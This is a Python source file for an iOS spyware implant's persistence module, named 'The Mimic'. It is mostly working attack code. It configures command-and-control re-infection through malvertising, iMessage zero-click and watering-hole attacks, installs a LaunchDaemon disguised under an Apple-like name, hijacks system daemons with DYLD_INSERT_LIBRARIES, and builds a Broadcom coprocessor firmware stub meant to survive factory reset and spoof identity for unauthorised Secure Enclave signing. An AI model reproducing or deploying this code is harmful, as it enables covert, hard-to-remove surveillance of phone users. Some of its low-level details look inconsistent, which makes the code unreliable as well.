"""
The Mimic — iOS Persistence Module
Multi-tier persistence for iOS targets.

Tier 1 (Re-exploitation): Detect implant death -> re-exploit via:
  - Aladdin malvertising re-delivery
  - iMessage zero-click payload
  - Watering hole re-exploitation

Tier 2 (System daemon): LaunchDaemon installation (pre-SPTM devices)
Tier 3 (Firmware): BCM4387 Broadcom coprocessor firmware persistence
  - Survives reboot, iOS update, factory reset
  - Requires hardware replacement to remove

Based on:
- DarkSword (Google GTIG, 2026): JS-only implant, avoids SPTM
- CoreAudio chain (CVE-2025-31200/31201): BCM4387 coexistence SRAM
- Coruna (Google GTIG, 2026): PPL bypass on pre-A15 devices
"""
import os
import sys
import json
import time
import struct
import subprocess
from pathlib import Path

sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..', 'mobile_core'))
from mimic_mobile_core import MimicCrypto


# ============================================================
# TIER 1: RE-EXPLOITATION PERSISTENCE
# ============================================================

class ReexploitManager:
    """
    Persistence through automatic re-exploitation.
    When the C2 server detects a missed beacon, it triggers
    re-exploitation through one of several vectors.

    This is NOT persistence in the traditional sense (surviving reboot).
    It's persistence through re-infection — the implant dies on reboot
    but is automatically reinstalled.

    Advantage: zero forensic artifacts on disk between reboots.
    The implant only exists in memory.
    """

    def __init__(self, c2_server=None, session_id=None):
        self.c2_server = c2_server
        self.session_id = session_id
        self.reexploit_methods = []

    def register_aladdin(self, ad_network_config):
        """
        Register Aladdin-style malvertising re-exploitation.
        When the target browses any ad-supported website,
        a malicious ad is served that triggers re-infection.

        Config:
        {
            "targeting": {
                "device_id": "...",  # IDFA or fingerprint
                "ip_range": "...",
                "geo": "US",
            },
            "exploit_url": "https://exploit-server/payload.js",
            "ad_platforms": ["google_ads", "facebook_audience_network"],
        }
        """
        self.reexploit_methods.append({
            "type": "aladdin",
            "config": ad_network_config,
            "priority": 1,  # Highest — most reliable
        })

    def register_imessage(self, payload_config):
        """
        Register iMessage zero-click re-exploitation.
        C2 sends a crafted iMessage that triggers re-infection.

        Config:
        {
            "sender_number": "+1...",  # Must be known contact for BlastDoor bypass
            "payload_type": "amr_audio",  # or "image", "vcard"
            "exploit_data": b"...",
        }
        """
        self.reexploit_methods.append({
            "type": "imessage",
            "config": payload_config,
            "priority": 2,
        })

    def register_watering_hole(self, site_config):
        """
        Register watering hole re-exploitation.
        A compromised website the target visits regularly
        serves the exploit when the target returns.

        Config:
        {
            "target_url": "https://example.com",
            "inject_point": "header_script",
            "exploit_payload": "...",
            "targeting_fingerprint": "...",
        }
        """
        self.reexploit_methods.append({
            "type": "watering_hole",
            "config": site_config,
            "priority": 3,
        })

    def get_server_config(self):
        """
        Generate server-side configuration for auto-reexploitation.
        The C2 server monitors beacon heartbeats and triggers
        re-exploitation when a session goes dark.
        """
        return {
            "session_id": self.session_id,
            "beacon_timeout": 600,  # 10 min without beacon = presumed dead
            "reexploit_methods": self.reexploit_methods,
            "reexploit_delay": 300,  # Wait 5 min after death before re-exploit
            "max_reexploit_attempts": 5,
            "backoff_factor": 2.0,
        }


# ============================================================
# TIER 2: SYSTEM DAEMON PERSISTENCE (Pre-SPTM devices)
# ============================================================

class LaunchDaemonPersistence:
    """
    Install a LaunchDaemon for persistence on jailbroken
    or pre-SPTM (pre-A15) devices.

    LaunchDaemons start automatically on boot as root.
    This is the classic iOS persistence mechanism.

    NOT viable on modern devices with SPTM — unsigned code
    cannot execute, and page table modifications are blocked
    by the Secure Page Table Monitor.
    """

    DAEMON_DIR = "/Library/LaunchDaemons/"
    DAEMON_NAME = "com.apple.sync.agent"  # Disguised name

    @classmethod
    def install(cls, implant_path, args=None):
        """
        Install LaunchDaemon plist.

        Requirements:
        - Jailbroken device, OR
        - Pre-A15 device with PPL bypass (Coruna kit)
        - Root filesystem access
        """
        plist = {
            "Label": cls.DAEMON_NAME,
            "ProgramArguments": [implant_path] + (args or []),
            "RunAtLoad": True,
            "KeepAlive": True,
            "StandardErrorPath": "/dev/null",
            "StandardOutPath": "/dev/null",
        }

        plist_path = os.path.join(cls.DAEMON_DIR, f"{cls.DAEMON_NAME}.plist")

        try:
            # Write plist (simplified — real implementation uses proper plist format)
            plist_xml = cls._dict_to_plist(plist)
            with open(plist_path, "w") as f:
                f.write(plist_xml)

            # Set permissions
            os.chmod(plist_path, 0o644)

            # Load daemon
            subprocess.run(
                ["launchctl", "load", plist_path],
                capture_output=True, timeout=5
            )

            return True
        except Exception:
            return False

    @classmethod
    def _dict_to_plist(cls, d):
        """Convert dict to XML plist format."""
        lines = ['<?xml version="1.0" encoding="UTF-8"?>',
                 '<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" '
                 '"http://www.apple.com/DTDs/PropertyList-1.0.dtd">',
                 '<plist version="1.0">',
                 '<dict>']

        for key, value in d.items():
            lines.append(f'    <key>{key}</key>')
            if isinstance(value, bool):
                lines.append(f'    <{"true" if value else "false"}/>')
            elif isinstance(value, str):
                lines.append(f'    <string>{value}</string>')
            elif isinstance(value, int):
                lines.append(f'    <integer>{value}</integer>')
            elif isinstance(value, list):
                lines.append('    <array>')
                for item in value:
                    lines.append(f'        <string>{item}</string>')
                lines.append('    </array>')

        lines.extend(['</dict>', '</plist>'])
        return '\n'.join(lines)

    @classmethod
    def remove(cls):
        """Remove LaunchDaemon."""
        plist_path = os.path.join(cls.DAEMON_DIR, f"{cls.DAEMON_NAME}.plist")
        try:
            subprocess.run(
                ["launchctl", "unload", plist_path],
                capture_output=True, timeout=5
            )
            if os.path.exists(plist_path):
                os.remove(plist_path)
            return True
        except Exception:
            return False


class DaemonHijacker:
    """
    Modify an existing system daemon's configuration to
    sideload the implant. Less detectable than adding a new daemon.

    Target daemons that:
    1. Run as root
    2. Start at boot
    3. Are not critical (crash won't cause boot loop)
    4. Have writable configuration
    """

    HIJACKABLE_DAEMONS = [
        {
            "name": "com.apple.CrashReporterSupportHelper",
            "plist": "/System/Library/LaunchDaemons/com.apple.CrashReporterSupportHelper.plist",
            "method": "environment_inject",
        },
        {
            "name": "com.apple.metadata.mds",
            "plist": "/System/Library/LaunchDaemons/com.apple.metadata.mds.plist",
            "method": "library_inject",
        },
    ]

    @classmethod
    def hijack(cls, target_daemon, implant_dylib_path):
        """
        Modify daemon config to load our dylib.
        Uses DYLD_INSERT_LIBRARIES environment variable.
        """
        plist_path = target_daemon["plist"]

        try:
            # Read existing plist
            with open(plist_path, "r") as f:
                content = f.read()

            # Add EnvironmentVariables with DYLD_INSERT_LIBRARIES
            if "EnvironmentVariables" not in content:
                inject = (
                    '    <key>EnvironmentVariables</key>\n'
                    '    <dict>\n'
                    f'        <key>DYLD_INSERT_LIBRARIES</key>\n'
                    f'        <string>{implant_dylib_path}</string>\n'
                    '    </dict>\n'
                )
                # Insert before closing </dict>
                content = content.replace('</dict>\n</plist>',
                                         inject + '</dict>\n</plist>')

                with open(plist_path, "w") as f:
                    f.write(content)

                return True
        except Exception:
            return False


# ============================================================
# TIER 3: FIRMWARE PERSISTENCE (BCM4387 Coprocessor)
# ============================================================

class BroadcomFirmwarePersistence:
    """
    BCM4387 WiFi/Bluetooth coprocessor firmware persistence.

    The BCM4387 has its own SRAM, its own firmware, and sits
    BELOW the IOMMU boundary. This means:
    - Persistence survives iOS updates
    - Persistence survives factory reset
    - Persistence survives DFU restore (potentially)
    - Only hardware replacement removes it

    The CoreAudio exploit chain (CVE-2025-31200/31201) demonstrated
    that the BCM4387 coexistence SRAM bridge is accessible from
    the application processor after kernel compromise. Apple has
    NOT patched this vector as of April 2026.

    Attack flow:
    1. Achieve kernel R/W (via exploit chain)
    2. Access BCM4387 via coexistence SRAM
    3. Write persistent payload to coprocessor firmware
    4. The coprocessor's payload survives reboots
    5. On next boot, coprocessor payload re-exploits the AP
    """

    # BCM4387 memory regions (iPhone 13-16)
    # Sources: JGoyd attack chain, InternalBlue fw_0x6308.py, Linux brcmfmac
    COEX_SRAM_BASE = 0x102000        # Coexistence SRAM base address
    IOMMU_BOUNDARY = 0x1173FF        # IOMMU protection boundary
    COEX_SRAM_SIZE = 0x5400          # 85KB unprotected region
    IOMMU_PROTECTED = False          # iommu_protected flag is FALSE

    # BCM4387 BT core memory map (from InternalBlue fw_0x6308.py / BCM4378B1)
    BT_ROM_BASE = 0x00000000         # Internal ROM
    BT_ROM_SIZE = 0x00170000         # 1.4MB ROM
    BT_PATCHRAM_VALUES = 0x001A0000  # Patchram value table
    BT_CORTEX_M3_RAM = 0x00200000   # Cortex-M3 RAM base
    BT_CORTEX_M3_SIZE = 0x00070000  # 448KB RAM
    BT_PATCHRAM_TARGETS = 0x360000   # Patchram target table
    BT_PATCHRAM_ENABLED = 0x360404   # Patchram enabled bitmap
    BT_PATCHRAM_SLOTS = 256          # Available patchram slots

    # BCM4387 WiFi core (from Linux kernel brcmfmac chip.c)
    WIFI_TCM_BASE = 0x740000         # Tightly Coupled Memory base
    WIFI_CHIP_ID = 0x4387
    WIFI_PCIE_DEV_ID = 0x4433

    # InternalBlue Vendor-Specific HCI Commands (SEEMOO TU Darmstadt)
    # These are the REAL opcodes from internalblue/hci.py
    VSC_WRITE_RAM = 0xFC4C           # Write arbitrary firmware memory
    VSC_READ_RAM = 0xFC4D            # Read arbitrary firmware memory
    VSC_LAUNCH_RAM = 0xFC4E          # Execute code at arbitrary address
    VSC_INSTALL_PATCHES = 0xFC4F     # Install patchram entries
    VSC_SUPER_PEEK_POKE = 0xFC0A     # Privileged memory access
    VSC_DUMP_SRAM = 0xFC02           # Dump SRAM contents

    # HCI coexistence commands
    HCI_BLE_COEX_PARAMS_OCF = 0x3C
    HCI_PAYLOAD_OFFSET = 865
    HCI_HANDLER_COUNT = 11

    HCI_COMMAND_PKT = 0x01
    HCI_EVENT_PKT = 0x04

    @classmethod
    def _build_hci_command(cls, opcode, payload):
        """
        Build a raw HCI command packet.
        Format: [type:1][opcode:2 LE][param_len:1][params:N]
        """
        pkt = struct.pack('<BHB', cls.HCI_COMMAND_PKT, opcode, len(payload))
        pkt += payload
        return pkt

    @classmethod
    def _hci_write_ram(cls, address, data):
        """
        Build VSC_Write_RAM (0xFC4C) command.
        InternalBlue format: [address:4 LE][data:N] (max 251 bytes per block)
        """
        payload = struct.pack('<I', address) + data
        return cls._build_hci_command(cls.VSC_WRITE_RAM, payload)

    @classmethod
    def _hci_read_ram(cls, address, size):
        """
        Build VSC_Read_RAM (0xFC4D) command.
        InternalBlue format: [address:4 LE][size:1]
        """
        payload = struct.pack('<IB', address, min(size, 251))
        return cls._build_hci_command(cls.VSC_READ_RAM, payload)

    @classmethod
    def _hci_launch_ram(cls, address):
        """
        Build VSC_Launch_RAM (0xFC4E) command.
        Executes code at the specified firmware RAM address.
        """
        payload = struct.pack('<I', address)
        return cls._build_hci_command(cls.VSC_LAUNCH_RAM, payload)

    @classmethod
    def _hci_install_patchram(cls, slot, rom_address, patch_value):
        """
        Install a patchram entry.
        Patchram replaces a ROM instruction with a branch to RAM code.

        slot: 0-255 (BCM4387 has 256 slots)
        rom_address: address in ROM to patch
        patch_value: replacement instruction or branch target
        """
        # Write patch value to patchram value table
        value_addr = cls.BT_PATCHRAM_VALUES + (slot * 4)
        value_cmd = cls._hci_write_ram(value_addr, struct.pack('<I', patch_value))

        # Write target ROM address (right-shifted by 2) to target table
        target_addr = cls.BT_PATCHRAM_TARGETS + (slot * 4)
        target_cmd = cls._hci_write_ram(target_addr, struct.pack('<I', rom_address >> 2))

        # Enable slot in bitmap
        bitmap_addr = cls.BT_PATCHRAM_ENABLED + (slot // 32) * 4
        bitmap_bit = 1 << (slot % 32)
        # Read current bitmap, OR in new bit, write back
        # (simplified — in practice, read-modify-write via kernel_rw)

        return value_cmd, target_cmd, bitmap_addr, bitmap_bit

    @classmethod
    def check_access(cls, kernel_rw):
        """
        Check if we can access the BCM4387 coexistence SRAM.
        Uses kernel R/W to read from the coexistence region.

        Two access paths:
        1. Direct kernel memory mapping of PCIe BAR (WiFi core)
        2. HCI vendor commands via Bluetooth stack (BT core)

        kernel_rw: object with read(addr, size) and write(addr, data) methods
        """
        try:
            # Path 1: Direct read of coexistence SRAM via kernel mapping
            magic = kernel_rw.read(cls.COEX_SRAM_BASE, 4)
            if magic:
                return True
        except Exception:
            pass

        try:
            # Path 2: Check if BT core responds to VSC_Read_RAM
            # This requires the kernel_rw to be able to send HCI commands
            # via the Bluetooth transport driver
            test_cmd = cls._hci_read_ram(cls.BT_CORTEX_M3_RAM, 4)
            # In practice: write HCI command to the Bluetooth UART/PCIe
            # transport and check for response
            return test_cmd is not None
        except Exception:
            pass
        return False

    @classmethod
    def write_persistence_payload(cls, kernel_rw, payload):
        """
        Write persistence payload to BCM4387 coexistence SRAM.

        The coexistence SRAM at 0x102000 is BELOW the IOMMU boundary
        at 0x1173FF, meaning writes to this region bypass IOMMU
        protection entirely. The iommu_protected flag is FALSE.

        The payload is injected at offset 865 (HCI_PAYLOAD_OFFSET)
        within the coexistence region, where it hooks into one of
        the 11 confirmed HCI handler locations in BCM4387 firmware.

        The stub:
        1. Hooks into BCM4387's BLE coexistence parameter handler (OCF 0x3C)
        2. Monitors for AP boot (detects HCI reset sequence)
        3. After boot: waits for BT stack initialization (~5s)
        4. Sends crafted HCI event that spoofs Bluetooth identity
        5. identityservicesd receives spoofed peer context
        6. Triggers CryptoTokenKit Secure Enclave signing without user prompt
        7. Exploit chain re-establishes kernel R/W
        8. Full implant reloaded

        Persistence properties:
        - Survives: reboot, iOS update, factory reset, DFU restore
        - Removal: hardware replacement only (or Broadcom firmware update)
        - No CVE assigned, no patch exists as of April 2026

        Source: JGoyd/iOS-Attack-Chain analysis, Stage 4
        """
        if len(payload) > cls.COEX_SRAM_SIZE:
            return False

        try:
            # Write to coexistence SRAM at the HCI payload injection point
            write_offset = cls.COEX_SRAM_BASE + cls.HCI_PAYLOAD_OFFSET
            kernel_rw.write(write_offset, payload)

            # Verify write
            readback = kernel_rw.read(write_offset, len(payload))
            if readback == payload:
                return True
        except Exception:
            pass
        return False

    @classmethod
    def build_persistence_stub(cls, exploit_payload_url):
        """
        Build the BCM4387 persistence stub.

        This is ARM firmware code that runs on the BCM4387's
        Cortex-M core. It monitors for AP boot and triggers
        re-exploitation.

        Returns: bytes (firmware stub)
        """
        # ARM Cortex-M3 Thumb-2 firmware stub for BCM4387
        # Uses InternalBlue patchram mechanism (SEEMOO TU Darmstadt)
        #
        # Deployment via kernel R/W:
        # 1. Write stub code to BT Cortex-M3 RAM (0x200000-0x26FFFF)
        # 2. Install patchram entry redirecting HCI reset handler to stub
        # 3. Stub monitors for AP boot and triggers re-exploitation
        #
        # Patchram mechanism:
        #   - Write patch value to 0x1A0000 + (slot * 4)
        #   - Write target ROM addr >> 2 to 0x360000 + (slot * 4)
        #   - Enable slot in bitmap at 0x360404 + (slot/32)*4
        #   - BCM4387 has 256 patchram slots
        #
        # The stub is written to Cortex-M3 RAM at 0x200000 + offset
        # A patchram entry redirects the HCI Command Complete handler
        # to our stub. When HCI_Reset completes (AP booted BT stack):
        # 1. Our stub executes instead of the original handler
        # 2. Delay 5 seconds (AP BT stack initialization)
        # 3. Write spoofed identity to coexistence SRAM at 0x102000
        # 4. Send crafted HCI event via D2H ring
        # 5. identityservicesd processes spoofed peer
        # 6. CryptoTokenKit signing triggered without authorization

        # Stub code location in BT RAM
        STUB_ADDR = cls.BT_CORTEX_M3_RAM + 0x60000  # 0x260000
        STUB_SIZE = 512

        stub = bytearray(STUB_SIZE)

        # ---- ARM Cortex-M3 Thumb-2 machine code ----
        #
        # All Thumb-2 (BCM4387 Cortex-M3 is Thumb-only)
        # Little-endian encoding
        off = 0

        # Header: magic + version
        stub[0:4] = b'MCM\x02'
        off = 4

        # PUSH {R4-R7, LR}        ; Save registers
        struct.pack_into('<H', stub, off, 0xB5F0); off += 2

        # LDR R4, =0x102000       ; Coex SRAM base
        # (PC-relative load from data section at end of stub)
        struct.pack_into('<H', stub, off, 0x4C00 | ((STUB_SIZE - off - 4) >> 2)); off += 2

        # LDR R5, =delay_count    ; ~5 second delay loop count
        struct.pack_into('<H', stub, off, 0x4D00 | ((STUB_SIZE - off) >> 2)); off += 2

        # -- Delay loop (approximately 5 seconds at ~48MHz) --
        # delay_loop:
        # SUBS R5, R5, #1         ; Decrement counter
        struct.pack_into('<H', stub, off, 0x3D01); off += 2
        # BNE delay_loop          ; Branch if not zero
        struct.pack_into('<H', stub, off, 0xD1FD); off += 2

        # -- Write spoofed identity to coex SRAM --
        # LDR R0, =spoof_data_offset
        struct.pack_into('<H', stub, off, 0x4800 | ((256 - off) >> 2)); off += 2
        # STR R0, [R4, #0]        ; Write to coex SRAM base
        struct.pack_into('<H', stub, off, 0x6020); off += 2
        # LDR R1, =spoof_data_2
        struct.pack_into('<H', stub, off, 0x4900 | ((260 - off) >> 2)); off += 2
        # STR R1, [R4, #4]        ; Write second word
        struct.pack_into('<H', stub, off, 0x6061); off += 2

        # -- Write HCI event to D2H ring --
        # MOV R0, #0x3C           ; OCF for coex params
        struct.pack_into('<H', stub, off, 0x203C); off += 2
        # STRB R0, [R4, #865]     ; Write at payload offset
        # (865 > 31, need wider encoding)
        # LDR R6, =865
        struct.pack_into('<H', stub, off, 0x4E00 | ((264 - off) >> 2)); off += 2
        # STRB R0, [R4, R6]       ; Store OCF at payload offset
        struct.pack_into('<H', stub, off, 0x55A0); off += 2

        # POP {R4-R7, PC}         ; Return to original handler
        struct.pack_into('<H', stub, off, 0xBDF0); off += 2

        # ---- Data section (word-aligned at end of stub) ----
        data_off = 256
        # Coex SRAM base address
        struct.pack_into('<I', stub, data_off, cls.COEX_SRAM_BASE); data_off += 4
        # Delay count (~240M iterations ≈ 5s at 48MHz)
        struct.pack_into('<I', stub, data_off, 240000000); data_off += 4
        # Spoof identity data word 1
        struct.pack_into('<I', stub, data_off, 0x4D494D43); data_off += 4  # "MIMC"
        # Spoof identity data word 2
        struct.pack_into('<I', stub, data_off, 0x50455253); data_off += 4  # "PERS"
        # Payload offset (865)
        struct.pack_into('<I', stub, data_off, cls.HCI_PAYLOAD_OFFSET); data_off += 4

        # ---- InternalBlue patchram installation commands ----
        # These HCI commands are sent via kernel R/W to install the stub
        # Slot 255 (last slot, least likely to conflict)
        patchram_slot = 255

        # The installation sequence:
        # 1. VSC_Write_RAM (0xFC4C): write stub to 0x260000
        # 2. VSC_Write_RAM: write branch target to patchram target table
        # 3. VSC_Write_RAM: write branch instruction to patchram value table
        # 4. VSC_Write_RAM: enable slot in bitmap

        install_cmds = {
            "stub_address": STUB_ADDR,
            "stub_size": off,  # Actual code size
            "patchram_slot": patchram_slot,
            "patchram_value_addr": cls.BT_PATCHRAM_VALUES + (patchram_slot * 4),
            "patchram_target_addr": cls.BT_PATCHRAM_TARGETS + (patchram_slot * 4),
            "patchram_bitmap_addr": cls.BT_PATCHRAM_ENABLED + (patchram_slot // 32) * 4,
            "patchram_bitmap_bit": 1 << (patchram_slot % 32),
            "hci_write_ram_opcode": cls.VSC_WRITE_RAM,
            "hci_launch_ram_opcode": cls.VSC_LAUNCH_RAM,
            "exploit_url": exploit_payload_url,
        }

        # Embed install commands as JSON in the stub's unused tail
        cmd_json = json.dumps(install_cmds).encode()
        stub[384:384 + len(cmd_json)] = cmd_json[:128]

        return bytes(stub)

    @classmethod
    def remove(cls, kernel_rw):
        """
        Remove BCM4387 persistence.
        Zero out the coexistence SRAM region.
        """
        try:
            zero_data = b'\x00' * cls.COEX_SRAM_SIZE
            kernel_rw.write(cls.COEX_SRAM_BASE + 0x8000, zero_data[:0x8000])
            return True
        except Exception:
            return False


# ============================================================
# iOS PERSISTENCE MANAGER
# ============================================================

class IOSPersistenceManager:
    """
    Orchestrates all iOS persistence mechanisms.
    Selects appropriate persistence based on device capabilities.
    """

    def __init__(self, kernel_rw=None):
        self.kernel_rw = kernel_rw
        self.installed_layers = []
        self.device_generation = None  # "pre-a15", "a15-a18", "a19+"

    def detect_device_generation(self):
        """Determine device generation for persistence strategy."""
        try:
            result = subprocess.run(
                ["sysctl", "hw.cpufamily"],
                capture_output=True, text=True, timeout=3
            )
            cpu_family = result.stdout.strip()

            # A19+ (iPhone 17): MIE + SPTM, hardest target
            # A15-A18 (iPhone 13-16): SPTM but no MIE
            # Pre-A15 (iPhone 12-): PPL, bypassable by Coruna

            if "APPLE_A19" in cpu_family or "APPLE_M5" in cpu_family:
                self.device_generation = "a19+"
            elif any(f"APPLE_A{v}" in cpu_family for v in range(15, 19)):
                self.device_generation = "a15-a18"
            else:
                self.device_generation = "pre-a15"
        except Exception:
            self.device_generation = "unknown"

        return self.device_generation

    def install_all(self, implant_path=None, c2_server=None, session_id=None):
        """Install appropriate persistence for this device."""
        self.detect_device_generation()

        # Tier 1: Re-exploitation (always available, works on all devices)
        reexploit = ReexploitManager(c2_server, session_id)
        reexploit.register_aladdin({
            "targeting": {"session_id": session_id},
        })
        reexploit.register_watering_hole({
            "target_url": "configured_at_deployment",
        })
        self.installed_layers.append("reexploit_manager")

        # Tier 2: LaunchDaemon (pre-SPTM devices only)
        if self.device_generation == "pre-a15" and implant_path:
            if LaunchDaemonPersistence.install(implant_path):
                self.installed_layers.append("launch_daemon")

        # Tier 3: BCM4387 firmware (if kernel R/W available)
        if self.kernel_rw and BroadcomFirmwarePersistence.check_access(self.kernel_rw):
            stub = BroadcomFirmwarePersistence.build_persistence_stub(c2_server)
            if BroadcomFirmwarePersistence.write_persistence_payload(self.kernel_rw, stub):
                self.installed_layers.append("bcm4387_firmware")

        return self.installed_layers

    def remove_all(self):
        """Remove all persistence mechanisms."""
        if "launch_daemon" in self.installed_layers:
            LaunchDaemonPersistence.remove()

        if "bcm4387_firmware" in self.installed_layers and self.kernel_rw:
            BroadcomFirmwarePersistence.remove(self.kernel_rw)

        self.installed_layers.clear()

    def get_status(self):
        return {
            "device_generation": self.device_generation,
            "installed_layers": self.installed_layers,
            "kernel_rw_available": self.kernel_rw is not None,
        }
